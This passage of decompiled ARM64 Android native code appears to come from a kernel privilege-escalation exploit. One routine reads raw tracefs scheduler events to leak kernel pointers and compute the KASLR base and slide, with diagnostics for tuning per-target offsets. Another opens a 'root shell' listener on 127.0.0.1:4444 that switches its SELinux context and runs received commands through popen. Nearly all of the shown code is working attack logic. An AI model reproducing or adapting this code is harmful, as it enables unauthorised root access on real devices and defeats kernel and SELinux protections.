                if ((long)uVar41 < 2) {
                  uVar41 = 1;
                }
                if (0x3f < uVar41) {
                  uVar41 = 0x40;
                }
                local_28c = 0;
                do {
                  snprintf((char *)local_168,0x100,
                           "/sys/kernel/tracing/per_cpu/cpu%d/trace_pipe_raw",(ulong)uVar35);
                  iVar14 = open((char *)local_168,0x800);
                  if (-1 < iVar14) {
                    pvVar42 = malloc(0x4000);
                    if (pvVar42 != (void *)0x0) {
                      uVar21 = read(iVar14,pvVar42,0x4000);
                      uVar9 = DAT_00118b5c;
                      iVar15 = DAT_00118b64;
                      uVar10 = DAT_00118b68;
                      pcVar24 = DAT_00118c68;
                      lVar29 = DAT_0013fd88;
                      lVar34 = DAT_0013fd90;
                      pcVar17 = DAT_0013fd98;
                      lVar20 = DAT_0013fda0;
                      pcVar19 = DAT_0013fda8;
                      uVar37 = DAT_0013fdb8;
                      uVar11 = DAT_0013ff4c;
                      iVar5 = DAT_001bff90;
                      while (DAT_00118b5c = uVar9, DAT_00118b64 = iVar15, DAT_00118b68 = uVar10,
                            DAT_00118c68 = pcVar24, DAT_0013fd88 = lVar29, DAT_0013fd90 = lVar34,
                            DAT_0013fd98 = pcVar17, DAT_0013fda0 = lVar20, DAT_0013fda8 = pcVar19,
                            DAT_0013fdb8 = uVar37, DAT_0013ff4c = uVar11, DAT_001bff90 = iVar5,
                            0 < (long)uVar21) {
                        uVar25 = 0;
                        lVar26 = (long)DAT_00118b60;
                        lVar27 = (long)iVar15;
                        bVar12 = DAT_0013fd80 == 0;
                        bVar13 = DAT_0013fd84 != 0;
                        pcVar2 = DAT_00118c78 + (long)pcVar24;
                        local_288 = DAT_0013fdb0;
                        do {
                          uVar30 = uVar21 - uVar25;
                          uVar3 = uVar30;
                          if (0xfff < uVar30) {
                            uVar3 = 0x1000;
                          }
                          if (0x13 < uVar30) {
                            uVar30 = 0x10;
                            uVar23 = uVar37;
                            lVar28 = lVar29;
                            do {
                              puVar39 = (uint *)((long)pvVar42 + uVar30 + uVar25);
                              uVar33 = (ulong)*puVar39 & 0x1f;
                              uVar32 = (uint)uVar33;
                              lVar29 = lVar28;
                              if (uVar32 == 0) break;
                              if (uVar32 < 3) {
                                lVar44 = 4;
                              }
                              else {
                                lVar4 = 0xc;
                                if (uVar32 != 0x1e) {
                                  lVar4 = 0x10;
                                }
                                lVar44 = 8;
                                if (uVar32 != 0x1d) {
                                  lVar44 = lVar4;
                                }
                                if (uVar32 < 0x1d) {
                                  lVar44 = uVar33 * 4 + 4;
                                }
                              }
                              uVar30 = lVar44 + uVar30;
                              if (uVar3 < uVar30) break;
                              uVar33 = uVar23;
                              if ((uVar32 - 3 < 0x1a) &&
                                 (puVar39 = puVar39 + 1, uVar9 == (ushort)*puVar39)) {
                                uVar32 = uVar32 << 2;
                                if (lVar26 + 8U <= (ulong)uVar32) {
                                  iVar43 = 0;
                                  if ((-1 < iVar15) && (lVar27 + 4U <= (ulong)uVar32)) {
                                    iVar43 = *(int *)((long)puVar39 + lVar27);
                                  }
                                  cVar31 = '\0';
                                  if ((-1 < (int)uVar10) && (uVar10 < uVar32)) {
                                    cVar31 = *(char *)((long)puVar39 + (ulong)uVar10);
                                  }
                                  pcVar40 = *(char **)((long)puVar39 + lVar26);
                                  pcVar17 = pcVar17 + 1;
                                  DAT_0013fd98 = pcVar17;
                                  if (uVar23 < 0x10) {
                                    uVar33 = uVar23 + 1;
                                    DAT_0013fdb8 = uVar33;
                                    (&DAT_001bff50)[uVar23] = iVar43;
                                    uVar37 = uVar33;
                                  }
                                  if (cVar31 == '\x01') {
                                    lVar20 = lVar20 + 1;
                                    DAT_0013fda0 = lVar20;
                                  }
                                  if (iVar5 == iVar43 || (((int)uVar11 < 1 || lVar27 < 0) || bVar12)
                                     ) {
LAB_0010f4e8:
                                    lVar34 = lVar34 + 1;
                                    bVar7 = true;
                                    DAT_0013fd90 = lVar34;
                                    bVar6 = bVar13;
                                  }
                                  else {
                                    uVar23 = 0;
                                    do {
                                      if ((ulong)uVar11 - 1 == uVar23) goto LAB_0010f500;
                                      uVar1 = uVar23 + 1;
                                      piVar16 = &DAT_001bff94 + uVar23;
                                      uVar23 = uVar1;
                                    } while (*piVar16 != iVar43);
                                    if (uVar1 < uVar11) goto LAB_0010f4e8;
LAB_0010f500:
                                    bVar7 = false;
                                    bVar6 = false;
                                  }
                                  bVar8 = false;
                                  if (-1 < (int)uVar10) {
                                    bVar8 = bVar6;
                                  }
                                  bVar6 = false;
                                  if (!(bool)(bVar8 & cVar31 != '\0')) {
                                    bVar6 = bVar7;
                                  }
                                  if (((bVar6) && (pcVar40 != (char *)0x0)) &&
                                     (pcVar24 != (char *)0x0)) {
                                    if ((pcVar40 < pcVar2) ||
                                       (((int)pcVar40 - (int)pcVar2 & 0x1fffffU) != 0)) {
                                      pcVar19 = pcVar19 + 1;
                                      DAT_0013fda8 = pcVar19;
                                    }
                                    else {
LAB_0010f57c:
                                      lVar29 = lVar28 + 1;
                                      local_288 = local_288 + 1;
                                      DAT_0013fd88 = lVar29;
                                      DAT_0013fdb0 = local_288;
                                      if ((int)local_28c < 0x10000) {
                                        (&DAT_0013ff50)[(int)local_28c] = pcVar40;
                                        local_28c = local_28c + 1;
                                      }
                                    }
                                  }
                                  else if ((bVar6) &&
                                          (lVar29 = lVar28 + 1, DAT_0013fd88 = lVar29,
                                          pcVar40 != (char *)0x0)) goto LAB_0010f57c;
                                }
                              }
                              uVar23 = uVar33;
                              lVar28 = lVar29;
                            } while (uVar30 + 4 <= uVar3);
                          }
                          uVar25 = uVar25 + 0x1000;
                        } while (uVar25 < uVar21);
                        uVar21 = read(iVar14,pvVar42,0x4000);
                        uVar9 = DAT_00118b5c;
                        iVar15 = DAT_00118b64;
                        uVar10 = DAT_00118b68;
                        pcVar24 = DAT_00118c68;
                        lVar29 = DAT_0013fd88;
                        lVar34 = DAT_0013fd90;
                        pcVar17 = DAT_0013fd98;
                        lVar20 = DAT_0013fda0;
                        pcVar19 = DAT_0013fda8;
                        uVar37 = DAT_0013fdb8;
                        uVar11 = DAT_0013ff4c;
                        iVar5 = DAT_001bff90;
                      }
                      free(pvVar42);
                    }
                    close(iVar14);
                  }
                  uVar35 = uVar35 + 1;
                } while (uVar35 != (uint)uVar41);
                FUN_0010d61c("[*] tracefs raw=%lu pid_pass=%lu io_pass=%lu align_pass=%lu align_drop=%lu io_one=%lu\n"
                             ,DAT_0013fd98,DAT_0013fd90,DAT_0013fd88,DAT_0013fdb0,DAT_0013fda8,
                             DAT_0013fda0);
                if (DAT_0013fdb8 != 0) {
                  iVar14 = snprintf((char *)local_168,0xa0,"%s%u",&DAT_00101df4,(ulong)DAT_001bff50)
                  ;
                  if ((1 < DAT_0013fdb8) && (iVar14 < 0x96)) {
                    uVar41 = 1;
                    do {
                      iVar15 = snprintf((char *)((long)local_168 + (long)iVar14),0xa0 - (long)iVar14
                                        ,"%s%u",&DAT_00102066,(ulong)(&DAT_001bff50)[uVar41]);
                      uVar41 = uVar41 + 1;
                      if (DAT_0013fdb8 <= uVar41) break;
                      iVar14 = iVar15 + iVar14;
                    } while (iVar14 < 0x96);
                  }
                  FUN_0010d61c("[*] tracefs first pids: %s\n",local_168);
                }
                if ((int)local_28c < 8) {
                  FUN_0010d61c("[-] tracefs only %d samples after filters\n",local_28c);
                  if (DAT_0013fd98 == (char *)0x0) {
                    pcVar19 = 
                    "[-] diagnose: 0 raw events; tracepoint not firing. Check %s stays 1 during hold, and that OFF_TRACE_WCHAN is nonzero (currently 0x%llx).\n"
                    ;
                    pcVar17 = "/sys/kernel/tracing/tracing_on";
                    pcVar24 = DAT_00118c68;
                  }
                  else {
                    if (DAT_00118c68 == (char *)0x0) {
                      FUN_0010d61c(
                                  "[-] diagnose: %lu raw events, but OFF_TRACE_WCHAN=0 so the alignment gate is off and only 2MB rounding is possible. Set OFF_TRACE_WCHAN in targets_gen.h.\n"
                                  );
                      return (char *)0x0;
                    }
                    pcVar19 = 
                    "[-] diagnose: %lu raw events, %lu dropped by alignment gate. Candidates in trace_wchan_candidates may include the real site; try Q2_KASLR_SOURCE=verify after setting it, or use --trace-wchan-manual.\n"
                    ;
                    pcVar17 = DAT_0013fd98;
                    pcVar24 = DAT_0013fda8;
                  }
                }
                else {
                  FUN_0010d61c("[*] tracefs samples=%d\n",local_28c);
                  qsort(&DAT_0013ff50,(ulong)local_28c,8,FUN_0010f9e8);
                  uVar41 = 0;
                  lVar20 = 0;
                  iVar14 = 0;
                  do {
                    iVar15 = (int)uVar41;
                    uVar21 = (ulong)iVar15;
                    uVar35 = local_28c;
                    if ((int)local_28c <= iVar15 + 1) {
                      uVar35 = iVar15 + 1;
                    }
                    uVar41 = (ulong)uVar35;
                    do {
                      if ((&DAT_0013ff50)[uVar21] != (&DAT_0013ff50)[iVar15]) {
                        uVar41 = uVar21 & 0xffffffff;
                        break;
                      }
                      uVar21 = uVar21 + 1;
                    } while ((long)uVar21 < (long)(ulong)local_28c);
                    iVar5 = (int)uVar41 - iVar15;
                    lVar34 = (&DAT_0013ff50)[iVar15];
                    if (iVar5 <= iVar14) {
                      iVar5 = iVar14;
                      lVar34 = lVar20;
                    }
                    lVar20 = lVar34;
                    iVar14 = iVar5;
                  } while ((int)uVar41 < (int)local_28c);
                  FUN_0010d61c("[*] tracefs mode=%016llx votes=%d/%d\n",lVar20,iVar5,local_28c);
                  if (iVar5 < 8) {
                    FUN_0010d61c("[-] tracefs mode too weak (%d/%d < 8 votes)\n",iVar5,local_28c);
                    return (char *)0x0;
                  }
                  if (DAT_00118c68 == (char *)0x0) {
                    pcVar17 = (char *)(lVar20 - ((ulong)DAT_00118c78 & 0x1fffff) &
                                       0xffffffffffe00000 | (ulong)DAT_00118c78 & 0x1fffff);
                    FUN_0010d61c("[*] tracefs via 2MB rounding\n");
                  }
                  else {
                    pcVar17 = (char *)(lVar20 - (long)DAT_00118c68);
                    FUN_0010d61c("[*] tracefs via OFF_TRACE_WCHAN=0x%llx\n");
                  }
                  if ((pcVar17 != (char *)0x0) &&
                     ((((uint)DAT_00118c78 ^ (uint)pcVar17) & 0x1fffff) == 0)) {
                    lVar20 = 0;
                    if (DAT_00118c78 <= pcVar17) {
                      lVar20 = (long)pcVar17 - (long)DAT_00118c78;
                    }
                    FUN_0010d61c("[+] tracefs-leak-ok base=%016llx slide=%016llx samples=%d\n",
                                 pcVar17,lVar20,local_28c);
                    return pcVar17;
                  }
                  pcVar19 = "[-] tracefs base %016llx not granule-aligned with link %016llx\n";
                  pcVar24 = DAT_00118c78;
                }
                FUN_0010d61c(pcVar19,pcVar17,pcVar24);
                return (char *)0x0;
              }
            }
            puVar22 = (undefined4 *)__errno(iVar15);
            FUN_0010d61c("[-] tracing_on failed errno=%d\n",*puVar22);
            iVar14 = open("/sys/kernel/tracing/events/sched/sched_blocked_reason/enable",1);
            if (-1 < iVar14) {
              write(iVar14,&DAT_00102ad1,1);
              close(iVar14);
            }
            DAT_0013fdc8 = 1;
            ppVar38 = apStack_268;
            do {
              pthread_join(*ppVar38,(void **)0x0);
              pvVar36 = (void *)((long)pvVar36 - 1);
              ppVar38 = ppVar38 + 1;
            } while (pvVar36 != (void *)0x0);
            return (char *)0x0;
          }
        }
        puVar22 = (undefined4 *)__errno(iVar15);
        FUN_0010d61c("[-] tracefs enable failed errno=%d\n",*puVar22);
        DAT_0013fdc8 = 1;
        ppVar38 = apStack_268;
        do {
          pthread_join(*ppVar38,(void **)0x0);
          pvVar36 = (void *)((long)pvVar36 - 1);
          ppVar38 = ppVar38 + 1;
        } while (pvVar36 != (void *)0x0);
        return (char *)0x0;
      }
    }
  }
  FUN_0010d61c("[-] tracefs format parse failed\n");
  return (char *)0x0;
}



undefined8 FUN_0010f91c(ulong param_1)

{
  long lVar1;
  undefined8 local_30;
  undefined8 uStack_28;
  
  if ((param_1 & 0xffffffc0) == 0) {
    lVar1 = syscall(0xb2);
    (&DAT_0013fdcc)[param_1 & 0x3f] = (int)lVar1;
  }
  FUN_0010feb0(1,&DAT_0013fdc0);
  while (DAT_0013fdc4 == 0) {
    usleep(0x32);
  }
  if (DAT_0013fdc8 == 0) {
    do {
      uStack_28 = 50000000;
      local_30 = 0;
      syscall(0x62,&DAT_0013fecc + (param_1 & 0x1f) * 4,0x80,0,&local_30,0,0);
    } while (DAT_0013fdc8 == 0);
  }
  return 0;
}



int FUN_0010f9e8(ulong *param_1,ulong *param_2)

{
  return (uint)(*param_2 < *param_1) - (uint)(*param_1 < *param_2);
}



undefined8 FUN_0010fa04(void)

{
  int __fd;
  int iVar1;
  __pid_t _Var2;
  int iVar3;
  int *piVar4;
  char *pcVar5;
  ssize_t sVar6;
  undefined4 *puVar7;
  FILE *__stream;
  FILE *__stream_00;
  size_t __n;
  char acStack_1844 [4096];
  char local_844 [2048];
  sockaddr local_44;
  undefined4 local_34;
  
  __fd = socket(2,1,0);
  if (__fd < 0) {
    piVar4 = (int *)__errno();
    pcVar5 = strerror(*piVar4);
    FUN_0010d61c("[sh] socket: %s\n",pcVar5);
  }
  else {
    local_34 = 1;
    setsockopt(__fd,1,2,&local_34,4);
    local_44.sa_family = 2;
    builtin_strncpy(local_44.sa_data,"\x11\\\x7f",4);
    local_44.sa_data[4] = '\0';
    local_44.sa_data[5] = '\x01';
    iVar1 = bind(__fd,&local_44,0x10);
    if (-1 < iVar1) {
      listen(__fd,8);
      FUN_0010d61c("[sh] root shell ready on 127.0.0.1:%d\n",0x115c);
      while( true ) {
        while (iVar1 = accept(__fd,(sockaddr *)0x0,(socklen_t *)0x0), iVar1 < 0) {
          piVar4 = (int *)__errno();
          if (*piVar4 != 4) {
            FUN_0010d61c("[sh] accept errno=%d\n");
            usleep(100000);
          }
        }
        _Var2 = fork();
        if (_Var2 == 0) break;
        close(iVar1);
        do {
          _Var2 = waitpid(-1,(int *)0x0,1);
        } while (0 < _Var2);
      }
      _Var2 = setsid();
      FUN_0010fd04(_Var2);
      iVar3 = open("/proc/self/attr/exec",1);
      if (iVar3 < 0) {
        puVar7 = (undefined4 *)__errno();
        FUN_0010d61c("[sh] attr/exec open errno=%d\n",*puVar7);
      }
      else {
        sVar6 = write(iVar3,"u:r:shell:s0",0xc);
        if (sVar6 != 0xc) {
          FUN_0010d61c("[sh] attr/exec write short: %zd\n",sVar6);
        }
        close(iVar3);
      }
      dup2(iVar1,0);
      dup2(iVar1,1);
      iVar3 = open("/dev/null",1);
      if (-1 < iVar3) {
        dup2(iVar3,2);
        close(iVar3);
      }
      close(iVar1);
      close(__fd);
      __stream = fdopen(0,"r");
      if (__stream == (FILE *)0x0) {
                    // WARNING: Subroutine does not return
        _exit(1);
      }
      pcVar5 = fgets(local_844,0x800,__stream);
      while (pcVar5 != (char *)0x0) {
        pcVar5 = strchr(local_844,10);
        if (pcVar5 != (char *)0x0) {
          *pcVar5 = '\0';
        }
        if ((local_844[0] != '\0') &&
           (__stream_00 = popen(local_844,"r"), __stream_00 != (FILE *)0x0)) {
          while (pcVar5 = fgets(acStack_1844,0x1000,__stream_00), pcVar5 != (char *)0x0) {
            __n = strlen(acStack_1844);
            write(1,acStack_1844,__n);
          }
          pclose(__stream_00);
        }
        pcVar5 = fgets(local_844,0x800,__stream);
      }
                    // WARNING: Subroutine does not return
      _exit(0);
    }
    piVar4 = (int *)__errno();
    iVar1 = *piVar4;
    pcVar5 = strerror(iVar1);
    FUN_0010d61c("[sh] bind :%d errno=%d (%s)\n",0x115c,iVar1,pcVar5);
    close(__fd);
  }
  return 0;
}



int FUN_0010fd04(void)

{
  long lVar1;
  ulong uVar2;
  undefined1 auVar3 [16];
  int iVar4;
  long lVar5;
  ulong uVar6;
  ulong uVar7;
  byte bVar8;
  byte bVar9;
  byte bVar10;
  byte bVar11;
  byte bVar12;
  byte bVar13;
  byte bVar14;
  byte bVar15;
  byte bVar16;
  byte bVar18;
  byte bVar19;
  byte bVar20;
  byte bVar21;
  byte bVar22;
  byte bVar23;
  byte bVar24;
  undefined1 auVar17 [16];
  cpu_set_t local_90;
  
  local_90.__bits[0xf] = 0;
  local_90.__bits[0xe] = 0;
  local_90.__bits[0xd] = 0;
  local_90.__bits[0xc] = 0;
  local_90.__bits[0xb] = 0;
  local_90.__bits[10] = 0;
  local_90.__bits[9] = 0;
  local_90.__bits[8] = 0;
  local_90.__bits[7] = 0;
  local_90.__bits[6] = 0;
  local_90.__bits[5] = 0;
  local_90.__bits[4] = 0;
  local_90.__bits[3] = 0;
  local_90.__bits[2] = 0;
  local_90.__bits[1] = 0;
  lVar5 = sysconf(0x61);
  uVar6 = 0;
  lVar1 = lVar5;
  if (lVar5 < 2) {
    lVar1 = 1;
  }
  uVar7 = lVar1 - 1;
  if (0x1e < uVar7) {
    uVar7 = 0x1f;
  }
  local_90.__bits[0] = 0;
  if (3 < lVar5) {
    uVar6 = uVar7 + 1 & 0x3c;
    uVar2 = uVar6 - 4 >> 2;
    if (uVar2 < 3) {
      if (uVar2 == 0) {
        bVar12 = 8;
        bVar13 = 0;
        bVar14 = 0;
        bVar15 = 0;
        bVar8 = 4;
        bVar9 = 0;
        bVar10 = 0;
        bVar11 = 0;
        bVar16 = 1;
        bVar18 = 0;
        bVar19 = 0;
        bVar20 = 0;
        bVar21 = 2;
        bVar22 = 0;
        bVar23 = 0;
        bVar24 = 0;
      }
      else if (uVar2 == 1) {
        bVar12 = 0x88;
        bVar13 = 0;
        bVar14 = 0;
        bVar15 = 0;
        bVar8 = 0x44;
        bVar9 = 0;
        bVar10 = 0;
        bVar11 = 0;
        bVar16 = 0x11;
        bVar18 = 0;
        bVar19 = 0;
        bVar20 = 0;
        bVar21 = 0x22;
        bVar22 = 0;
        bVar23 = 0;
        bVar24 = 0;
      }
      else {
        if (uVar2 != 2) goto LAB_0010fe08;
        bVar12 = 0x88;
        bVar13 = 8;
        bVar14 = 0;
        bVar15 = 0;
        bVar8 = 0x44;
        bVar9 = 4;
        bVar10 = 0;
        bVar11 = 0;
        bVar16 = 0x11;
        bVar18 = 1;
        bVar19 = 0;
        bVar20 = 0;
        bVar21 = 0x22;
        bVar22 = 2;
        bVar23 = 0;
        bVar24 = 0;
      }
    }
    else if (uVar2 < 5) {
      if (uVar2 == 3) {
        bVar12 = 0x88;
        bVar13 = 0x88;
        bVar14 = 0;
        bVar15 = 0;
        bVar8 = 0x44;
        bVar9 = 0x44;
        bVar10 = 0;
        bVar11 = 0;
        bVar16 = 0x11;
        bVar18 = 0x11;
        bVar19 = 0;
        bVar20 = 0;
        bVar21 = 0x22;
        bVar22 = 0x22;
        bVar23 = 0;
        bVar24 = 0;
      }
      else if (uVar2 == 4) {
        bVar12 = 0x88;
        bVar13 = 0x88;
        bVar14 = 8;
        bVar15 = 0;
        bVar8 = 0x44;
        bVar9 = 0x44;
        bVar10 = 4;
        bVar11 = 0;
        bVar16 = 0x11;
        bVar18 = 0x11;
        bVar19 = 1;
        bVar20 = 0;
        bVar21 = 0x22;
        bVar22 = 0x22;
        bVar23 = 2;
        bVar24 = 0;
      }
      else {
LAB_0010fe08:
        bVar12 = 0x88;
        bVar13 = 0x88;
        bVar14 = 0x88;
        bVar15 = 0x88;
        bVar8 = 0x44;
        bVar9 = 0x44;
        bVar10 = 0x44;
        bVar11 = 0x44;
        bVar16 = 0x11;
        bVar18 = 0x11;
        bVar19 = 0x11;
        bVar20 = 0x11;
        bVar21 = 0x22;
        bVar22 = 0x22;
        bVar23 = 0x22;
        bVar24 = 0x22;
      }
    }
    else if (uVar2 == 5) {
      bVar12 = 0x88;
      bVar13 = 0x88;
      bVar14 = 0x88;
      bVar15 = 0;
      bVar8 = 0x44;
      bVar9 = 0x44;
      bVar10 = 0x44;
      bVar11 = 0;
      bVar16 = 0x11;
      bVar18 = 0x11;
      bVar19 = 0x11;
      bVar20 = 0;
      bVar21 = 0x22;
      bVar22 = 0x22;
      bVar23 = 0x22;
      bVar24 = 0;
    }
    else {
      if (uVar2 != 6) goto LAB_0010fe08;
      bVar12 = 0x88;
      bVar13 = 0x88;
      bVar14 = 0x88;
      bVar15 = 8;
      bVar8 = 0x44;
      bVar9 = 0x44;
      bVar10 = 0x44;
      bVar11 = 4;
      bVar16 = 0x11;
      bVar18 = 0x11;
      bVar19 = 0x11;
      bVar20 = 1;
      bVar21 = 0x22;
      bVar22 = 0x22;
      bVar23 = 0x22;
      bVar24 = 2;
    }
    bVar8 = bVar8 | bVar16;
    bVar9 = bVar9 | bVar18;
    bVar10 = bVar10 | bVar19;
    bVar11 = bVar11 | bVar20;
    auVar17[1] = bVar9;
    auVar17[0] = bVar8;
    auVar17[2] = bVar10;
    auVar17[3] = bVar11;
    auVar17._4_4_ = 0;
    auVar17[8] = bVar12 | bVar21;
    auVar17[9] = bVar13 | bVar22;
    auVar17[10] = bVar14 | bVar23;
    auVar17[0xb] = bVar15 | bVar24;
    auVar17._12_4_ = 0;
    auVar3[1] = bVar9;
    auVar3[0] = bVar8;
    auVar3[2] = bVar10;
    auVar3[3] = bVar11;
    auVar3._4_4_ = 0;
    auVar3[8] = bVar12 | bVar21;
    auVar3[9] = bVar13 | bVar22;
    auVar3[10] = bVar14 | bVar23;
    auVar3[0xb] = bVar15 | bVar24;
    auVar3._12_4_ = 0;
    auVar17 = NEON_ext(auVar17,auVar3,8,1);
    local_90.__bits[0] =
         CONCAT17(auVar17[7],
                  CONCAT16(auVar17[6],
                           CONCAT15(auVar17[5],
                                    CONCAT14(auVar17[4],
                                             CONCAT13(bVar11 | auVar17[3],
                                                      CONCAT12(bVar10 | auVar17[2],
                                                               CONCAT11(bVar9 | auVar17[1],
                                                                        bVar8 | auVar17[0])))))));
    if (uVar7 + 1 == uVar6) goto LAB_0010fe8c;
  }
  do {
    local_90.__bits[0] = local_90.__bits[0] | 1L << (uVar6 & 0x3f);
    if (0x1e < uVar6) break;
    uVar6 = uVar6 + 1;
  } while ((long)uVar6 < lVar5);
LAB_0010fe8c:
  iVar4 = sched_setaffinity(0,0x80,&local_90);
  return iVar4;
}



int FUN_0010feb0(int param_1,int *param_2)

{
  char cVar1;
  bool bVar2;
  int iVar3;
  
  if (DAT_001c0090 == '\0') {
    do {
      iVar3 = *param_2;
      cVar1 = '\x01';
      bVar2 = (bool)ExclusiveMonitorPass(param_2,0x10);
      if (bVar2) {
        *param_2 = iVar3 + param_1;
        cVar1 = ExclusiveMonitorsStatus();
      }
    } while (cVar1 != '\0');
    return iVar3;
  }
  LOAcquire();
  iVar3 = *param_2;
  *param_2 = iVar3 + param_1;
  LORelease();
  return iVar3;
}



void _INIT_0(void)

{
  uint uVar1;
  int iVar2;
  char acStack_6c [92];
  
  uVar1 = getauxval(0x10);
  if ((uVar1 >> 8 & 1) == 0) {
    DAT_001c0090 = 0;
    return;
  }
  iVar2 = __system_property_get("ro.arch",acStack_6c);
  if (0 < iVar2) {
    iVar2 = strncmp(acStack_6c,"exynos9810",10);
    DAT_001c0090 = iVar2 != 0;
    return;
  }
  DAT_001c0090 = 1;
  return;
}



void FUN_0010ff78(void)

{
  if (DAT_001c0098 != 0) {
    return;
  }
  FUN_0010ff9c();
  return;
}



// WARNING: Globals starting with '_' overlap smaller symbols at the same address

void FUN_0010ff9c(ulong param_1,long param_2)

{
  ulong uVar1;
  ulong uVar2;
  uint uVar3;
  ulong uVar4;
  ulong uVar5;
  byte bVar7;
  undefined1 auVar6 [16];
  byte bVar9;
  undefined1 auVar8 [16];
  byte bVar10;
  byte bVar12;
  undefined1 auVar11 [16];
  undefined1 auVar13 [16];
  byte bVar15;
  undefined1 auVar14 [16];
  byte bVar17;
  undefined1 auVar16 [16];
  undefined1 auVar18 [16];
  undefined1 auVar19 [16];
  
  uVar3 = (uint)param_1;
  if (((uint)(param_1 >> 0x3e) & 1) == 0) {
    uVar4 = 0;
  }
  else {
    uVar4 = *(ulong *)(param_2 + 0x10);
  }
  auVar14._8_8_ = param_1;
  auVar14._0_8_ = param_1;
  auVar6 = NEON_ushl(auVar14,_DAT_00101600,8);
  auVar8 = NEON_ushl(auVar14,_DAT_00101530,8);
  auVar13 = NEON_ushl(auVar14,_DAT_001015a0,8);
  auVar11 = NEON_ushl(auVar14,_DAT_001015f0,8);
  bVar7 = auVar6[2];
  bVar15 = auVar6[0xd] & 0x40;
  bVar9 = auVar8[1];
  bVar17 = auVar8[9] & 0x18;
  bVar10 = auVar13[0] & 2 | auVar11[0] & 0x10;
  bVar12 = auVar13[8] & 0x20 | auVar11[8] & 8;
  auVar16._8_8_ = uVar4;
  auVar16._0_8_ = uVar4;
  auVar19 = NEON_ushl(auVar16,_DAT_00101650,8);
  auVar14 = NEON_ushl(auVar16,_DAT_00101640,8);
  auVar11._3_5_ = 0;
  auVar11._0_3_ = CONCAT12(bVar7,CONCAT11(bVar9,bVar10)) & 0x3040ff;
  auVar11[8] = bVar12;
  auVar11[9] = bVar17;
  auVar11._10_3_ = 0;
  auVar11[0xd] = bVar15;
  auVar11._14_2_ = 0;
  auVar13._3_5_ = 0;
  auVar13._0_3_ = CONCAT12(bVar7,CONCAT11(bVar9,bVar10)) & 0x3040ff;
  auVar13[8] = bVar12;
  auVar13[9] = bVar17;
  auVar13._10_3_ = 0;
  auVar13[0xd] = bVar15;
  auVar13._14_2_ = 0;
  auVar18 = NEON_ext(auVar11,auVar13,8,1);
  auVar11 = NEON_ushl(auVar16,_DAT_00101490,8);
  auVar13 = NEON_ushl(auVar16,_DAT_00101520,8);
  auVar16 = NEON_ushl(auVar16,_DAT_00101560,8);
  uVar5 = CONCAT17(auVar18[7],
                   CONCAT16(auVar18[6],
                            CONCAT15(auVar18[5],
                                     CONCAT14(auVar18[4],
                                              CONCAT13(auVar18[3],
                                                       CONCAT12(bVar7 & 0x30 | auVar18[2],
                                                                CONCAT11(bVar9 & 0x40 | auVar18[1],
                                                                         bVar10 | auVar18[0])))))))
          | auVar8._0_8_ & 0x8000 |
          auVar6._0_8_ & 0x10000 | ((ulong)(uVar3 >> 7) & 1) << 10 |
          (param_1 & 0x1000000) >> 7 | (param_1 & 0x1000) >> 6 | uVar4 >> 5 & 4;
  bVar7 = auVar14[3] & 2 | auVar13[3] & 0x20;
  if ((param_1 & 0x10000000) != 0) {
    uVar5 = uVar5 | 0x3000000000000;
  }
  auVar8._0_6_ = ((uint6)CONCAT12(auVar11[5],CONCAT11(auVar19[4],bVar7)) & 0x40eff) << 0x18;
  auVar8._6_5_ = 0;
  auVar8[0xb] = auVar14[0xb] & 1;
  auVar8._12_2_ = 0;
  auVar8[0xe] = auVar13[0xe] & 0x40 | auVar19[0xe] & 4;
  auVar8[0xf] = auVar11[0xf] & 2;
  if ((uVar4 & 0x40000) != 0) {
    uVar5 = uVar5 | 0x180000000000;
  }
  auVar8 = NEON_ext(auVar8,auVar8,8,1);
  uVar5 = CONCAT17(auVar8[7],
                   CONCAT16(auVar8[6],
                            CONCAT15(auVar11[5] & 4 | auVar8[5],
                                     CONCAT14(auVar19[4] & 0xe | auVar8[4],
                                              CONCAT13(bVar7 | auVar8[3],auVar8._0_3_))))) |
          (param_1 & 0x100) >> 1 |
          auVar13._8_8_ & 0x200000000000 | (uVar4 >> 2 & 0x1f) << 0x25 |
          auVar11._0_8_ & 0x80000 | uVar4 >> 0x10 & 1 |
          uVar4 >> 4 & 0x10000000 | (uVar4 >> 0xd & 1) << 0x1a |
          CONCAT17(auVar16[7] & 1 | auVar14[0xf] & 8,
                   CONCAT16(auVar16[0xe],(uint6)(((uint5)(byte)((uVar4 >> 1) >> 0x20) & 1) << 0x20))
                  ) & 0xff80ffffffffffff | uVar5;
  if ((uVar3 >> 0xb & 1) != 0) {
    uVar2 = id_aa64isar1_el1;
    if ((uVar2 & 0xf0000000000) != 0) {
      uVar5 = uVar5 | 0x800000000000;
    }
    if (uVar2 >> 0x3c != 0) {
      uVar5 = uVar5 | 0x8000000000000;
    }
    uVar1 = uVar5 | 0x10000000000000;
    if (uVar2 >> 0x3d == 0) {
      uVar1 = uVar5;
    }
    uVar5 = uVar1 | 0x20000000000000;
    if (uVar2 >> 0x3c < 3) {
      uVar5 = uVar1;
    }
  }
  if ((param_1 & 1) != 0) {
    uVar5 = uVar5 | 0x300;
  }
  DAT_001c0098 = auVar6._0_8_ & 0x400000 | ((ulong)(uVar3 >> 0x10) & 1) << 0x12 |
                 (param_1 & 0x4000000) >> 3 | ((ulong)(uVar3 >> 0x16) & 1) << 0x1e |
                 (param_1 & 0x20000) >> 4 | (uVar4 >> 0x2e & 1) << 0x3a |
                 (uVar4 & 0x4000) << 0xd | auVar11._0_8_ & 0x80000000 | (uVar4 & 2) << 0x23 | uVar5
                 | 0x8000000000000000;
  return;
}



void _INIT_1(void)

{
  int iVar1;
  ulong uVar2;
  char local_70 [8];
  ulong uStack_68;
  undefined8 local_60;
  
  if (DAT_001c0098 != 0) {
    return;
  }
  iVar1 = __system_property_get("ro.arch",local_70);
  if ((iVar1 < 1) || (iVar1 = strncmp(local_70,"exynos9810",10), iVar1 != 0)) {
    uVar2 = getauxval(0x10);
    local_60 = getauxval(0x1a);
    local_70[0] = '\x18';
    local_70[1] = '\0';
    local_70[2] = '\0';
    local_70[3] = '\0';
    local_70[4] = '\0';
    local_70[5] = '\0';
    local_70[6] = '\0';
    local_70[7] = '\0';
    uStack_68 = uVar2;
    FUN_0010ff9c(uVar2 | 0x4000000000000000,local_70);
  }
  return;
}



void FUN_001102e0(void)

{
  (*(code *)(undefined *)0x0)();
  return;
}



void __libc_init(void)

{
  __libc_init();
  return;
}



void __cxa_atexit(void)

{
  __cxa_atexit();
  return;
}



void __register_atfork(void)

{
  __register_atfork();
  return;
}



// WARNING: Unknown calling convention -- yet parameter storage is locked

int setvbuf(FILE *__stream,char *__buf,int __modes,size_t __n)

{
  int iVar1;
  
